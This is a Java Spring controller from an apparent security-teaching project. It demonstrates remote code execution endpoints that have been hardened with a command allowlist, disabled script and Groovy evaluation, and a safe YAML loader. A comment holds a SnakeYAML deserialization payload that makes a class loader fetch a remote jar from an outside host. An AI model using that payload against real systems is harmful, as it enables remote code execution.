package org.joychou.controller;

import org.joychou.util.WebUtils;
import lombok.extern.slf4j.Slf4j;
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.sql.DriverManager;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.regex.Pattern;


/**
 * Java code execute
 *
 * @author JoyChou @ 2018-05-24
 */
@Slf4j
@RestController
@RequestMapping("/rce")
public class Rce {

    /**
     * Commands that the demo endpoints may run. Each one is executed directly (no shell) and
     * only with arguments that pass {@link #SAFE_ARG}.
     */
    private static final Set<String> ALLOWED_COMMANDS =
            new HashSet<>(Arrays.asList("whoami", "id", "date", "uname", "hostname", "uptime"));
    private static final Pattern SAFE_ARG = Pattern.compile("^[a-zA-Z0-9_.=-]+$");

    /**
     * Split the request value on whitespace and validate it against the allowlist.
     *
     * @return argv for ProcessBuilder, or null when the command is not allowed
     */
    private static List<String> toAllowedArgv(String cmd) {
        if (cmd == null || cmd.trim().isEmpty()) {
            return null;
        }
        List<String> argv = new ArrayList<>(Arrays.asList(cmd.trim().split("\\s+")));
        if (!ALLOWED_COMMANDS.contains(argv.get(0))) {
            return null;
        }
        for (String arg : argv.subList(1, argv.size())) {
            if (!SAFE_ARG.matcher(arg).matches()) {
                return null;
            }
        }
        return argv;
    }

    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        StringBuilder sb = new StringBuilder();
        List<String> argv = toAllowedArgv(cmd);
        if (argv == null) {
            return "Bad boy. I got u.";
        }

        try {
            Process p = new ProcessBuilder(argv).start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }

            if (p.waitFor() != 0) {
                if (p.exitValue() == 1)
                    return "Command exec failed!!";
            }

            inBr.close();
            in.close();
        } catch (Exception e) {
            return WebUtils.escapeHtml(e.toString());
        }
        return WebUtils.escapeHtml(sb.toString());
    }


    /**
     * <a href="http://localhost:8080/rce/ProcessBuilder?cmd=whoami">POC</a>
     */
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            List<String> argv = toAllowedArgv(cmd);
            if (argv == null) {
                return "Bad boy. I got u.";
            }
            ProcessBuilder processBuilder = new ProcessBuilder(argv);
            Process p = processBuilder.start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }
        } catch (Exception e) {
            return WebUtils.escapeHtml(e.toString());
        }

        return WebUtils.escapeHtml(sb.toString());
    }


    /**
     * Disabled: evaluating a script loaded from a user supplied URL is arbitrary code execution.
     *
     * @param jsurl js url
     */
    @GetMapping("/jscmd")
    public ResponseEntity<String> jsEngine(String jsurl) {
        // Loading and evaluating a script from a caller supplied URL is remote code execution by
        // design and cannot be made safe, so the endpoint no longer evaluates it.
        return ResponseEntity.status(HttpStatus.FORBIDDEN).body("Remote script execution is disabled.");
    }


    /**
     * http://localhost:8080/rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://test.joychou.org:8086/yaml-payload.jar%22]]]]
     * yaml-payload.jar: https://github.com/artsploit/yaml-payload
     *
     * @param content payloads
     */
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        // SafeConstructor only builds standard YAML types; arbitrary class instantiation (!!java.*) is rejected.
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    @GetMapping("/sec/yarm")
    public void secYarm(String content) {
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    /**
     * Disabled: evaluating user supplied Groovy is arbitrary code execution.
     * @param content groovy shell
     */
    @GetMapping("groovy")
    public ResponseEntity<String> groovyshell(String content) {
        // Evaluating caller supplied Groovy is remote code execution by design and cannot be
        // made safe, so the endpoint no longer evaluates it.
        return ResponseEntity.status(HttpStatus.FORBIDDEN).body("Groovy evaluation is disabled.");
    }



    public static void main(String[] args) throws Exception{
        Runtime.getRuntime().exec("touch /tmp/x");
    }
}

